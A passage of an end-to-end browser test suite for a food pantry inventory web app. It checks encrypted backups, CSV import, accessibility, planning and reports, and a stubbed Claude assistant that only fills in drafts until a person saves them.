    const file = await saveBackup(page, BACKUP_PASSWORD);
    assert.match(file.suggestedFilename(), /^pantry-backup-\d{4}-\d{2}-\d{2}-locked\.json$/);
    await page.waitForFunction(() => /locked with your password/.test(document.querySelector("#backup-status").textContent));
    assert.match(await page.textContent("#last-backup"), /Last backup saved/);
    assert.equal(await page.isVisible("#backup-dialog"), false);
    const text = await readFile(await file.path(), "utf8");
    for (const i of before.items) assert.ok(!text.includes(i.name), i.name);

    const other = await freshPage(PHONE);
    await open(other.page, "settings");
    const load = () => other.page.setInputFiles("#import-backup", { name: file.suggestedFilename(), mimeType: "application/json", buffer: Buffer.from(text) });
    const opens = async (password) => {
      await other.page.fill("#backup-form [name=password]", password);
      await other.page.click("#backup-form button[type=submit]");
    };
    await load();
    await other.page.waitForSelector("#backup-dialog[open]");
    assert.match(await other.page.textContent("#backup-dialog"), /Open a locked backup.*-locked\.json.*was saved on /s);
    await opens("beans rice corn pea");
    await other.page.waitForFunction(() => /doesn't open this file/.test(document.querySelector("#backup-form .status").textContent));
    await other.page.keyboard.press("Escape");
    assert.equal(await other.page.locator("#confirm-restore").count(), 0);
    await load();
    await opens(BACKUP_PASSWORD);
    await other.page.waitForSelector("#confirm-restore");
    assert.equal(await other.page.isVisible("#backup-dialog"), false);
    assert.match(await other.page.textContent("#backup-status"), new RegExp(`has ${SAMPLE} items.*Restoring replaces everything`));
    assert.equal((await saved(other.page))?.items.length || 0, 0, "nothing is replaced before the second press");
    await other.page.click("#confirm-restore");
    const now = await saved(other.page);
    for (const k of ["items", "transactions", "bags"]) assert.deepEqual(now[k], before[k], k);
    assert.deepEqual([...problems, ...other.problems], []);
    await context.close();
    await other.context.close();
  });

  test("a backup's password can be made up for you, and leaving it out takes a second press", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await page.click("#gs-sample");
    await open(page, "settings");
    let files = 0;
    page.on("download", () => files++);
    await page.click("#export-backup");
    assert.equal(await page.evaluate(() => document.activeElement.name), "password");
    await page.click("#backup-suggest");
    const field = page.locator("#backup-form [name=password]");
    const made = await field.inputValue();
    assert.match(made, /^([a-z2-9]{4}-){4}[a-z2-9]{4}$/);
    assert.equal(await field.getAttribute("type"), "text", "it can be read, to write it down");
    await page.click("#backup-plain");
    assert.match(await page.textContent("#backup-plain"), /anyone with the file can read it/);
    assert.equal(files, 0);
    const [file] = await Promise.all([page.waitForEvent("download"), page.click("#backup-form button[type=submit]")]);
    assert.ok(!(await readFile(await file.path(), "utf8")).includes(made));
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("sending a backup from a phone sends the locked file, even if the phone wants another press first", async () => {
    const context = await browser.newContext(PHONE);
    context.setDefaultTimeout(10000);
    await context.addInitScript(() => {
      window.sent = [];
      let fussy = 1; // Safari forgets a press if the file takes too long to lock
      navigator.canShare = () => true;
      navigator.share = async ({ files }) => {
        if (fussy-- > 0) throw new DOMException("no press", "NotAllowedError");
        window.sent.push([files[0].name, await files[0].text()]);
      };
    });
    const page = await context.newPage();
    await page.goto(base);
    await page.click("#gs-sample");
    await open(page, "settings");
    await page.click("#share-backup");
    await page.fill("#backup-form [name=password]", BACKUP_PASSWORD);
    await page.click("#backup-form button[type=submit]");
    await page.click("#backup-send");
    await page.waitForFunction(() => window.sent.length === 1);
    const [[name, text]] = await page.evaluate(() => window.sent);
    assert.match(name, /-locked\.json$/);
    assert.equal(JSON.parse(text).locked, 1);
    // Not a short word like "Rice": scrambled text this long has one in it now and then, by pure chance.
    assert.ok(!text.includes("Peanut butter"));
    await page.waitForFunction(() => /Backup sent/.test(document.querySelector("#backup-status").textContent));
    await context.close();
  });

  test("CSV import reports bad rows, combines dates and updates by name", async () => {
    const { page, context, problems } = await freshPage();
    const dir = await mkdtemp(join(tmpdir(), "pantry-"));
    const load = async (name, text) => {
      const file = join(dir, name);
      await writeFile(file, text);
      await page.setInputFiles("#import-csv", file);
    };
    await open(page, "settings");
    await load("items.csv", "name,quantity,expires\nBeans,4,2030-01-01\nBeans,6,2031-01-01\n,3,\nCorn,lots,\n");
    await page.waitForSelector("#confirm-import");
    assert.match(await page.textContent("#import-report"), /Ready to import 1 item/);
    assert.match(await page.textContent("#import-report"), /Skipped 2 rows/);
    await page.click("#confirm-import");
    assert.match(await page.textContent("#import-report"), /Imported 1 item\./);
    assert.deepEqual(await lotsOf(page, "Beans"), ["4@2030-01-01", "6@2031-01-01"]);

    // The same list again updates the item instead of adding a second one.
    await load("again.csv", "name,quantity,expires\nbeans,3,2030-01-01\n");
    await page.waitForSelector("#confirm-import");
    assert.match(await page.textContent("#import-report"), /0 new, 1 updating/);
    await page.click("#confirm-import");
    assert.equal((await saved(page)).items.length, 1);
    await open(page, "reports");
    assert.match(await page.textContent("#history-list"), /Spreadsheet import/);

    // A file with no valid rows never empties the inventory, even in Replace mode.
    await open(page, "settings");
    await page.selectOption("#import-mode", "replace");
    await load("empty.csv", "foo,bar\n1,2\n");
    await page.waitForFunction(() => /Nothing was imported/.test(document.querySelector("#import-report").textContent));
    assert.equal(await page.locator("#confirm-import").count(), 0);
    assert.equal((await saved(page)).items.length, 1);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("data from the first two versions is upgraded and kept", async () => {
    const context = await browser.newContext(PHONE);
    const page = await context.newPage();
    await page.goto(base);
    await page.evaluate(() => {
      localStorage.setItem("pantry.items.v1", JSON.stringify([{ id: "old1", name: "Old soup", quantity: 7, category: "Soups & meals" }]));
      localStorage.setItem("pantry.settings.v1", JSON.stringify({ pantryName: "Legacy Pantry" }));
    });
    await page.reload();
    assert.match(await page.textContent("#pantry-title"), /Legacy Pantry/);
    assert.match(await page.textContent("#banner"), /upgraded/);
    assert.deepEqual(await page.evaluate(() => Object.keys(localStorage).sort()), ["pantry.data.v2"]);

    await page.evaluate(() =>
      localStorage.setItem("pantry.data.v2", JSON.stringify({
        schemaVersion: 2,
        items: [{ id: "a", name: "Corn", quantity: 20, unit: "cans", expires: "2031-02-01", dateType: "best-by", category: "Canned vegetables" }],
        transactions: [{ id: "t1", type: "receive", date: "2026-12-01", recordedAt: "2026-12-01T10:00:00.000Z", itemId: "a", itemName: "Corn", unit: "cans", delta: 20, source: "Food bank" }],
        settings: { pantryName: "Second Pantry" },
      }))
    );
    await page.reload();
    await open(page, "handout");
    await qty(page, "Corn").fill("5");
    await page.click("#log-save");
    assert.deepEqual(await lotsOf(page, "Corn"), ["15@2031-02-01"]);
    await open(page, "reports");
    await page.selectOption("#history-type", "receive");
    await page.locator("#history-list").getByRole("button", { name: /^Undo/ }).click();
    assert.match(await toastText(page), /can't undo: only 15 cans of Corn left/);
    await context.close();
  });

  for (const colorScheme of ["light", "dark"]) {
    test(`phone layout: no sideways scrolling, clipped boxes or tiny buttons (${colorScheme})`, async () => {
      const { page, context, problems } = await freshPage({ viewport: { width: 360, height: 740 }, hasTouch: true, isMobile: true, colorScheme });
      const audit = () =>
        page.evaluate(() => {
          const root = document.querySelector("dialog[open]") || document;
          const seen = (n) => n.getClientRects().length && getComputedStyle(n).visibility !== "hidden";
          const words = (text) => text.toLowerCase().replace(/[^\p{L}\p{N}]+/gu, " ").trim();
          return {
            // People who talk to their phone say what they read on a button.
            unsaid: [...root.querySelectorAll("button[aria-label], a[aria-label]")].filter((b) => seen(b) && !words(b.getAttribute("aria-label")).includes(words(b.textContent))).map((b) => b.outerHTML.slice(0, 110)),
            overflow: document.documentElement.scrollWidth > window.innerWidth + 1,
            clipped: [...root.querySelectorAll(".box, .row, .items, .savebar, table")].filter((b) => seen(b) && b.scrollWidth > b.clientWidth + 1).map((b) => b.className || b.id),
            small: [...root.querySelectorAll("button:not(.namelink), a.button, a.big, a.mode, a.tab, select, input:not([type=checkbox]):not([type=radio]):not([type=file]), #setup-body .ticks label")]
              .filter((b) => seen(b) && Math.min(b.getBoundingClientRect().height, b.getBoundingClientRect().width) < 37)
              .map((b) => b.outerHTML.slice(0, 90)),
          };
        });
      const clean = { unsaid: [], overflow: false, clipped: [], small: [] };
      await page.waitForSelector("#preview-body svg");
      assert.deepEqual(await audit(), clean, "front page");
      await page.click("#gs-sample");
      for (const s of ["home", "plan", "receive", "handout", "count", "discard", "inventory", "reports", "donations", "settings", "assistant", "how", "more"]) {
        await open(page, s);
        assert.equal(await page.evaluate(() => window.scrollY), 0, `${s} opens at the top`);
        assert.deepEqual(await audit(), clean, s);
        if (["receive", "handout", "count", "discard"].includes(s)) {
          await page.locator("#log-rows .stepper button:last-child").first().click();
          assert.equal(await page.isVisible("#log-save"), true, `${s}: Save is on screen`);
          assert.deepEqual(await audit(), clean, `${s} with an item`);
        }
        if (s === "handout") {
          await page.click("#save-bag");
          await page.click("text=Save bag");
          const cut = await page.evaluate(() => [...document.querySelectorAll("#log-bags input, #log-bags button")].filter((n) => n.getBoundingClientRect().left < 0 || n.getBoundingClientRect().right > window.innerWidth).map((n) => n.textContent || n.id));
          assert.deepEqual([cut, await audit()], [[], clean], "naming a bag");
        }
      }
      await open(page, "setup");
      for (let step = 1; step <= 6; step++) {
        assert.equal(await page.evaluate(() => window.scrollY), 0, `setup step ${step} opens at the top`);
        assert.deepEqual(await audit(), clean, `setup step ${step}`);
        if (step === 3) await page.click("#setup-usual");
        await page.click("#setup-next");
      }
      assert.deepEqual(await audit(), clean, "setup finished");
      await page.click("#toast-undo");
      await open(page, "inventory");
      await page.locator(".itemrow").first().click();
      assert.deepEqual(await audit(), clean, "item");
      await page.click("#edit-item");
      assert.deepEqual(await audit(), clean, "edit");
      assert.deepEqual(problems, []);
      await context.close();
    });
  }

  test("text contrast meets WCAG AA in light and dark", async () => {
    for (const colorScheme of ["light", "dark"]) {
      const { page, context } = await freshPage({ ...(colorScheme === "light" ? LAPTOP : PHONE), colorScheme });
      const bad = [];
      for (const s of ["front", "home", "plan", "receive", "handout", "count", "discard", "inventory", "item", "reports", "donations", "settings", "assistant", "how", "more", "setup", "next", "next", "next", "next", "next"]) {
        if (await page.isVisible("#setup-usual")) await page.click("#setup-usual");
        if (s === "front") await page.waitForSelector("#preview-body svg");
        else if (s === "next") await page.click("#setup-next");
        else if (s === "item") await page.locator(".itemrow", { hasText: "Applesauce" }).click();
        else {
          if (s === "home") await page.click("#gs-sample");
          await open(page, s);
        }
        while (s === "setup" && (await page.isVisible("#setup-back"))) await page.click("#setup-back");
        if (s === "setup") await page.fill("#setup [name=pantryName]", "Hope Pantry");
        if (["receive", "count"].includes(s)) await page.locator("#log-rows .stepper button:last-child").nth(1).click();
        bad.push(
          ...(await page.evaluate((where) => {
            const cx = Object.assign(document.createElement("canvas"), { width: 1, height: 1 }).getContext("2d", { willReadFrequently: true });
            // Paint each layer in turn, so see-through and mixed colours come out as they look.
            const paint = (colors) => {
              cx.clearRect(0, 0, 1, 1);
              for (const c of colors) {
                cx.fillStyle = c;
                cx.fillRect(0, 0, 1, 1);
              }
              return [...cx.getImageData(0, 0, 1, 1).data].slice(0, 3);
            };
            const lum = (rgb) => rgb.map((v) => v / 255).map((v) => (v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)).reduce((t, v, i) => t + v * [0.2126, 0.7152, 0.0722][i], 0);
            const out = new Set();
            const walk = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
            while (walk.nextNode()) {
              const p = walk.currentNode.parentElement;
              if (!walk.currentNode.textContent.trim() || !p.getClientRects().length || p.closest(":disabled, .sr-only, .skip, option, svg, script")) continue;
              const layers = [];
              for (let n = p; n; n = n.parentElement) layers.unshift(getComputedStyle(n).backgroundColor);
              const style = getComputedStyle(p);
              const [a, b] = [lum(paint([...layers, style.color])), lum(paint(layers))];
              const ratio = (Math.max(a, b) + 0.05) / (Math.min(a, b) + 0.05);
              const big = parseFloat(style.fontSize) >= 24 || (parseFloat(style.fontSize) >= 18.66 && Number(style.fontWeight) >= 700);
              if (ratio < (big ? 3 : 4.5)) out.add(`${where}: "${walk.currentNode.textContent.trim().slice(0, 30)}" ${ratio.toFixed(2)}`);
            }
            return [...out];
          }, `${colorScheme} ${s}`))
        );
      }
      assert.deepEqual(bad, []);
      await context.close();
    }
  });

  test("the donation request is built from what's short", async () => {
    const { page, context, problems } = await freshPage();
    await page.click("#gs-sample");
    await page.locator("#todo-list li[data-kind=ask] button", { hasText: "Ask for it" }).first().click();
    await page.waitForSelector("#donations:not([hidden])");
    const draft = await page.inputValue("#draft");
    assert.match(draft, /Subject: Donation request from Sample Community Pantry/);
    assert.match(draft, /\(urgent\)/);
    assert.match(draft, /\(about [\d,]+ \w+\)/, "says how many");
    await page.uncheck("#donation-form [name=amounts]");
    assert.doesNotMatch(await page.inputValue("#draft"), /\(about/);
    const fresh = await page.inputValue("#draft");
    await page.fill("#draft", "Something else");
    await page.click("#regen");
    assert.equal(await page.inputValue("#draft"), fresh);
    assert.match(await page.textContent("#copy-status"), /Draft rebuilt/);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("editing an item doesn't undo stock moved in another window", async () => {
    const { page, context, problems } = await freshPage();
    await addItem(page, { name: "Beans", quantity: 10, par: 5 });
    await page.click(".itemrow");
    await page.click("#edit-item");
    // Meanwhile a household takes 3 in another window.
    const other = await context.newPage();
    await other.goto(base + "#handout");
    await qty(other, "Beans").fill("3");
    await other.click("#log-save");
    await page.waitForFunction(() => !document.querySelector("#banner").hidden);
    // Back to the open edit: rename only.
    await page.fill("#item-form [name=name]", "Black beans");
    await page.click("#save-btn");
    assert.deepEqual(await lotsOf(page, "Black beans"), ["7@none"]);

    // Changing the number after someone else did is refused, not guessed at.
    await page.click(".itemrow");
    await page.click("#edit-item");
    await qty(other, "beans").fill("1");
    await other.click("#log-save");
    await page.waitForFunction(() => JSON.parse(localStorage.getItem("pantry.data.v2")).items[0].quantity === 6);
    await page.fill("#lot-rows .lot-qty", "50");
    await page.click("#save-btn");
    assert.match(await page.textContent("#form-status"), /changed while the form was open|Not saved/);
    assert.deepEqual(await lotsOf(page, "Black beans"), ["6@none"]);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("keyboard: Enter moves between boxes without saving, dialogs close with Escape, pickers are reachable", async () => {
    const { page, context, problems } = await freshPage();
    await addItem(page, { name: "Beans", quantity: 10 });
    await addItem(page, { name: "Corn", quantity: 10 });
    await open(page, "receive");
    await qty(page, "Beans").fill("5");
    await qty(page, "Beans").press("Enter");
    await page.keyboard.type("7");
    assert.equal(await qty(page, "Corn").inputValue(), "7");
    await page.fill("#log-note", "from the church");
    await page.press("#log-note", "Enter");
    assert.deepEqual(await lotsOf(page, "Beans"), ["10@none"], "not saved yet");
    await page.focus(".skip");
    await page.keyboard.press("Enter");
    assert.equal(await page.evaluate(() => `${document.activeElement.id} ${location.hash}`), "main #receive", "the skip link stays on this screen");
    await open(page, "inventory");
    await page.locator(".itemrow").first().press("Enter");
    assert.equal(await page.isVisible("#item-dialog"), true);
    await page.keyboard.press("Escape");
    assert.equal(await page.isVisible("#item-dialog"), false);
    assert.equal(await page.evaluate(() => document.activeElement.className), "itemrow", "focus returns to the row");
    await open(page, "settings");
    await page.focus("#import-backup");
    assert.equal(await page.evaluate(() => document.activeElement.id), "import-backup");
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a count allows for food that was logged while someone was counting", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await addItem(page, { name: "Rice", quantity: 20 });
    await addItem(page, { name: "Corn", quantity: 20 });
    await open(page, "count");
    await qty(page, "Rice").fill("12");
    await qty(page, "Corn").fill("9");
    // Before the count is saved, a household takes 2 rice.
    await open(page, "handout");
    await qty(page, "Rice").fill("2");
    await page.click("#log-save");
    await open(page, "count");
    await page.click("#log-save");
    assert.match(await toastText(page), /1 number allowed for food logged since you counted/);
    assert.deepEqual((await saved(page)).items.map((i) => [i.name, i.quantity]), [["Rice", 10], ["Corn", 9]]);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("someone new sees it working before they type anything", async () => {
    const { page, context, problems } = await freshPage();
    await page.waitForSelector("#preview-body svg");
    assert.equal(await page.locator("#preview-body .todo-item").count(), 3);
    assert.equal(await page.isVisible("#today"), false);
    assert.equal(await page.evaluate(() => localStorage.getItem("pantry.data.v2")), null, "the preview saves nothing");
    await page.locator("nav").getByRole("link", { name: "How it works" }).click();
    assert.match(await page.textContent("#how"), /How it forecasts/);
    await page.goBack();
    await page.click("#gs-setup");
    await page.waitForSelector("#setup:not([hidden])");
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("the plan turns history into amounts, bags and targets that can be used", async () => {
    const { page, context, problems } = await freshPage({ permissions: ["clipboard-read", "clipboard-write"] });
    await page.click("#gs-sample");
    // From a warning on Home to the bags that solve it.
    await page.locator("#todo-list li[data-kind=push] button", { hasText: "Put in bags" }).first().click();
    await page.waitForSelector("#plan:not([hidden])");
    const orders = () => page.locator("#order-body tr .ask b").allTextContents();
    const four = await orders();
    await page.selectOption("#plan-weeks", "2");
    const two = await orders();
    assert.notDeepEqual(two, four);
    await page.reload();
    await open(page, "plan");
    assert.equal(await page.inputValue("#plan-weeks"), "2", "the choice is kept");
    assert.deepEqual(await orders(), two);

    await page.click("#order-copy");
    assert.match(await page.evaluate(() => navigator.clipboard.readText()), /^.+: [\d,]+ \w+(\n.+: [\d,]+ \w+)+$/);

    // Paper gets the whole list, not just what's unfolded on the screen.
    const all = Number((await page.textContent("#order-say")).match(/^\d+/)[0]);
    const printed = await page.evaluate(() => {
      window.print = () => (window.onPaper = document.querySelectorAll("#order-body tr").length);
      document.querySelector("#order-print").click();
      window.dispatchEvent(new Event("afterprint"));
      return [window.onPaper, document.querySelectorAll("#order-body tr").length];
    });
    assert.ok(all > 8);
    assert.deepEqual(printed, [all, 8]);

    // More households than food: it says so instead of promising bags that can't be filled.
    await page.fill("#bag-households", "400");
    assert.match(await page.textContent("#bag-say"), /food for only \d+ of 400 bags/);
    const households = () => page.evaluate(() => [document.querySelector("#bag-households").value, document.querySelector("#bag-less").disabled, document.querySelector("#bag-more").disabled]);
    await page.fill("#bag-households", "2");
    await page.click("#bag-less");
    assert.deepEqual(await households(), ["1", true, false]);
    await page.fill("#bag-households", "499");
    await page.click("#bag-more");
    assert.deepEqual(await households(), ["500", false, true]);
    await page.fill("#bag-households", "10");
    assert.deepEqual(await households(), ["10", false, false]);
    await page.locator("#bag-list .bag button").first().click();
    await open(page, "handout");
    const bag = page.locator("#log .quickbags button", { hasText: /^Plan / });
    await bag.click();
    assert.ok((await page.locator("#log-rows .row.on").count()) >= 5, "the bag fills the hand-out list");
    await page.reload();

    await open(page, "plan");
    const odd = page.locator("#targets-list li").first();
    const name = await odd.locator("strong").textContent();
    const to = Number((await odd.locator("button").textContent()).replace(/\D/g, ""));
    await odd.locator("button").click();
    assert.equal((await saved(page)).items.find((i) => i.name === name).par, to);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("an item shows how fast it goes, and gets a nutrition rank from its label", async () => {
    const { page, context, problems } = await freshPage();
    await page.click("#gs-sample");
    await open(page, "inventory");
    await page.locator(".itemrow", { hasText: "Applesauce" }).click();
    await page.waitForSelector("#item-dialog .movement svg .band");
    assert.match(await page.textContent("#item-dialog .movement"), /Usually \d+ to \d+ a week.*should last until/);
    await page.keyboard.press("Escape");

    await addItem(page, { name: "Refried beans", quantity: 4, category: "Beans & legumes" });
    await page.locator(".itemrow", { hasText: "Refried beans" }).click();
    await page.click("#edit-item");
    await page.click("#item-label summary");
    await page.fill("[name=satFat]", "1");
    await page.fill("[name=sodium]", "300");
    assert.match(await page.textContent("#label-rank"), /all three numbers/);
    await page.fill("[name=sugar]", "0");
    assert.match(await page.textContent("#label-rank"), /Choose sometimes.*sodium/i);
    await page.click("#save-btn");
    assert.deepEqual((await saved(page)).items.find((i) => i.name === "Refried beans").nutrition, { kind: "", satFat: 1, sodium: 300, sugar: 0, sugarIs: "added", whole: false });
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a report covers the period asked for, and its charts work from the keyboard", async () => {
    const { page, context, problems } = await freshPage();
    await page.click("#gs-sample");
    await open(page, "reports");
    const meals = async () => Number((await page.textContent("#hero-num")).replace(/,/g, ""));
    const month = await meals();
    await page.selectOption("#report-preset", "last-90");
    const quarter = await meals();
    assert.ok(quarter > month * 2, `${quarter} meals in 90 days, ${month} in 30`);
    await page.click("#metric [data-metric=visits]");
    await page.locator("#weekly-chart .slot").last().focus();
    assert.match(await page.textContent("#weekly-chart .viz-tip"), /to .*\d+ visits?/);
    // The chart adds up to the same total as the figures above it, even when the period isn't whole weeks.
    await page.selectOption("#report-preset", "last-30");
    await page.waitForSelector("#weekly-chart .slot"); // charts are drawn with the browser's next frame
    const visits = (await page.locator("#weekly-chart .slot").evaluateAll((all) => all.map((g) => Number(g.getAttribute("aria-label").match(/: (\d+) visit/)[1])))).reduce((n, v) => n + v, 0);
    assert.equal(visits, Number((await page.locator("#report-cards .num").first().textContent()).replace(/,/g, "")));
    await page.selectOption("#report-preset", "custom");
    await page.fill("#report-form [name=from]", "2001-01-01");
    await page.fill("#report-form [name=to]", "2001-01-31");
    assert.equal(await meals(), 0);
    assert.match(await page.textContent("#weekly-chart"), /Nothing was recorded/);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("the Claude assistant asks before it can do anything, and only ever fills in drafts", async () => {
    // A stand-in for Claude. No key, no network and no cost.
    const { page, context, problems } = await freshPage({ serviceWorkers: "block" });
    const sent = [];
    let hold = Promise.resolve(); // lets a test keep an answer waiting
    const KEY = "sk-ant-test-0123456789";
    const reply = (content, stop_reason = "end_turn") => ({ id: "msg_1", type: "message", role: "assistant", model: "claude-opus-5-6", content, stop_reason, stop_sequence: null, usage: { input_tokens: 2000, output_tokens: 200 } });
    await context.route("https://api.anthropic.com/**", async (route) => {
      const req = route.request();
      const cors = { "access-control-allow-origin": "*", "access-control-allow-headers": "*", "access-control-allow-methods": "*" };
      if (req.method() === "OPTIONS") return route.fulfill({ status: 204, headers: { ...cors, "access-control-allow-headers": req.headers()["access-control-request-headers"] || "*" } });
      const send = (status, body) => route.fulfill({ status, headers: cors, contentType: "application/json", body: JSON.stringify(body) });
      if ((await req.headerValue("authorization")) !== `Bearer ${KEY}`) return send(401, { type: "error", error: { type: "authentication_error", message: "invalid x-api-key" } });
      if (req.method() === "GET") return send(200, { id: "claude-opus-5-6", type: "model", display_name: "Claude Opus 5.6" });
      const body = req.postDataJSON();
      sent.push(body);
      await hold;
      if (body.output_config.format) {
        const corn = body.messages[0].content.at(-1).text.match(/(\S+)\tCanned corn\t/)[1];
        const lines = [
          { seen: "2 cs corn", item_id: corn, name: "Canned corn", quantity: 48, unit: "cans", category: "Canned vegetables", expires: "2030-05-01", sure: true },
          { seen: "tahini", item_id: "", name: "Tahini (16 oz)", quantity: 6, unit: "jars", category: "Other", expires: "", sure: true },
        ];
        return send(200, reply([{ type: "text", text: JSON.stringify({ lines, unreadable: [] }) }]));
      }
      if (!body.tools) return send(200, reply([{ type: "text", text: "Dear friends, could you help?" }]));
      if (body.messages.at(-1).content[0]?.type === "tool_result") return send(200, reply([{ type: "text", text: "Give out the <b>apples</b> first." }]));
      return send(200, reply([{ type: "tool_use", id: "toolu_1", name: "look_up_items", input: { words: "", filter: "wont_be_used_in_time" } }], "tool_use"));
    });

    await page.click("#gs-sample");
    await open(page, "donations");
    assert.equal(await page.isVisible("#ai-letter"), false, "not offered until a key is given");
    await open(page, "assistant");
    assert.equal(await page.evaluate(() => "PantryAnthropic" in window), false, "its code isn't loaded until it's wanted");
    await page.fill("#ai-key", "my password");
    await page.click("#ai-connect-btn");
    assert.match(await page.textContent("#ai-key-status"), /start with sk-ant-/);
    await page.fill("#ai-key", "sk-ant-wrong-0123456789");
    await page.click("#ai-connect-btn");
    await page.waitForFunction(() => /wasn't accepted/.test(document.querySelector("#ai-key-status").textContent));
    await page.fill("#ai-key", KEY);
    await page.click("#ai-connect-btn");
    await page.waitForSelector("#ai-on:not([hidden])");
    assert.equal(sent.length, 0, "connecting sends nothing about the pantry");
    await page.click("#ai-ask");
    assert.match(await page.textContent("#ai-status"), /Type a question first/);
    assert.equal(await page.evaluate(() => document.activeElement.id), "ai-question");

    const before = await saved(page);
    await page.locator("#ai-examples button").first().click();
    await page.waitForSelector("#ai-chat li");
    assert.match(await page.textContent("#ai-chat"), /Give out the <b>apples<\/b> first\..*Looking through the shelves\. Cost about 2¢/s);
    assert.deepEqual(await saved(page), before, "a question changes nothing");
    assert.match(sent[1].messages.at(-1).content[0].content, /"name":"Apples"/);

    // A delivery becomes a list. Nothing is saved until a person saves it.
    await page.setInputFiles("#ai-photo", "icons/icon-512.png");
    await page.fill("#ai-delivery", "2 cs corn, tahini");
    await page.click("#ai-read");
    await page.waitForSelector("#log[data-mode=receive]:not([hidden])");
    assert.equal(sent.at(-1).messages[0].content[0].source.media_type, "image/jpeg");
    assert.deepEqual(await saved(page), before, "reading a delivery changes nothing");
    assert.match(await page.textContent("#log-notes"), /Tahini \(16 oz\)” is new/);
    assert.equal(await qty(page, "Canned corn").inputValue(), "48");
    await page.click("#log-save");
    const corn = (d) => d.items.find((i) => i.name === "Canned corn").quantity;
    assert.equal(corn(await saved(page)), corn(before) + 48);

    await open(page, "donations");
    await page.click("#ai-letter");
    await page.waitForFunction(() => /Rewritten/.test(document.querySelector("#copy-status").textContent));
    assert.equal(await page.inputValue("#draft"), "Dear friends, could you help?");
    assert.match(await page.textContent("#copy-status"), /in your draft but not in this version/);

    // An answer that arrives late doesn't take anything away from someone who has moved on.
    let release;
    hold = new Promise((ok) => (release = ok));
    await open(page, "assistant");
    await page.fill("#ai-question", "First question");
    await page.click("#ai-ask");
    await page.fill("#ai-delivery", "2 cs corn, tahini");
    const asked = sent.length;
    await page.click("#ai-read");
    assert.match(await page.textContent("#ai-delivery-status"), /one thing at a time/);
    assert.deepEqual([sent.length, await page.textContent("#ai-ask"), await page.textContent("#ai-read")], [asked, "Stop", "Read it"]);
    await page.fill("#ai-question", "My next question");
    release();
    await page.waitForFunction(() => document.querySelectorAll("#ai-chat li").length === 2);
    assert.equal(await page.inputValue("#ai-question"), "My next question");
    hold = new Promise((ok) => (release = ok));
    await page.fill("#ai-delivery", "2 cs corn, tahini");
    await page.click("#ai-read");
    await open(page, "handout");
    await qty(page, "Canned corn").fill("2");
    release();
    await page.waitForSelector("#ai-ready:not([hidden])", { state: "attached" });
    assert.equal(await page.isVisible("#log[data-mode=handout]"), true, "still handing out");
    assert.equal(await qty(page, "Canned corn").inputValue(), "2");
    await open(page, "assistant");
    await page.click("#ai-ready");
    await page.waitForSelector("#log[data-mode=receive]:not([hidden])");
    assert.equal(await qty(page, "Canned corn").inputValue(), "48");

    // The key is in the page's memory and nowhere else.
    const kept = await page.evaluate(async () => JSON.stringify([{ ...localStorage }, { ...sessionStorage }, document.cookie, (await indexedDB.databases()).length, document.documentElement.outerHTML.includes("0123456789")]));
    assert.doesNotMatch(kept, /sk-ant/);
    assert.match(kept, /false\]$/);
    await open(page, "assistant");
    await page.click("#ai-forget");
    assert.equal(await page.isVisible("#ai-connect"), true);
    assert.deepEqual(problems.filter((x) => !/401/.test(x)), []);
    await context.close();
  });

  /** A page whose pantry has ten jars of peanut butter: four dated in 50 days, six in 140. Nine more were handed out before. */
  async function withButter(opts) {
    const p = await freshPage(opts);
    const { page } = p;
    const [soon, late, before] = [await day(page, 50), await day(page, 140), await day(page, -3)];
    await page.evaluate(
      ({ soon, late, before }) => {
        const base = { recordedAt: `${before}T15:00:00.000Z`, date: before, itemId: "pb", itemName: "Peanut butter", unit: "jars", category: "Canned protein", lbs: 0 };
        const transactions = [
          { ...base, id: "t1", type: "receive", source: "Food drive", delta: 13, lots: [{ expires: soon, delta: 13 }] },
          { ...base, id: "t2", type: "distribute", visitId: "v1", delta: -5, lots: [{ expires: soon, delta: -5 }] },
          { ...base, id: "t3", type: "distribute", visitId: "v2", delta: -4, lots: [{ expires: soon, delta: -4 }] },
        ];
        const items = [
          { id: "pb", name: "Peanut butter", unit: "jars", category: "Canned protein", location: "Shelf B2", barcodes: ["51500255162"], lots: [{ expires: soon, quantity: 4 }, { expires: late, quantity: 6 }] },
          { id: "rice", name: "Rice", unit: "bags", category: "Grains & pasta", quantity: 20 },
        ];
        localStorage.setItem("pantry.data.v2", JSON.stringify({ schemaVersion: 4, items, transactions, settings: {}, bags: [] }));
      },
      { soon, late, before }
    );
    await page.reload();
    return { ...p, soon, late, words: (d) => page.evaluate((x) => new Date(x + "T12:00").toLocaleDateString(undefined, { month: "short", day: "numeric", year: "numeric" }), d) };
  }
  async function openItem(page, name) {
    await open(page, "inventory");
    await page.locator(".itemrow", { hasText: name }).click();
    await page.waitForSelector("#item-dialog[open]");
  }
  const item = (page) => page.locator("#item-view");

  test("recalled food goes on hold: nobody can hand it out, everyone sees why, and it can come off hold", async () => {
    const { page, context, problems, soon, words } = await withButter(PHONE);
    await openItem(page, "Peanut butter");
    await item(page).getByRole("button", { name: "Put on hold" }).click();
    const form = page.locator("#hold-form");
    const boxes = form.getByRole("checkbox");
    assert.deepEqual([await boxes.count(), await boxes.nth(0).isChecked(), await boxes.nth(1).isChecked()], [2, true, true]);
    await boxes.nth(1).uncheck();
    assert.match(await form.textContent(), /9 jars with that date were handed out in 2 visits/);
    await form.getByLabel("Note").fill("FDA notice, lot 4412");
    await form.getByRole("button", { name: "Put on hold" }).click();
    assert.match(await toastText(page), /Put 4 jars of Peanut butter on hold/);
    const line = item(page).locator(".lotlist li").first();
    assert.match(await line.textContent(), /On hold.*Recalled.*FDA notice, lot 4412/s);
    assert.match(await item(page).locator(".lotlist").textContent(), /6 best by/);
    await page.keyboard.press("Escape");

    await page.locator("#filters .chip", { hasText: "On hold 1" }).click();
    assert.equal(await page.locator(".itemrow").count(), 1);
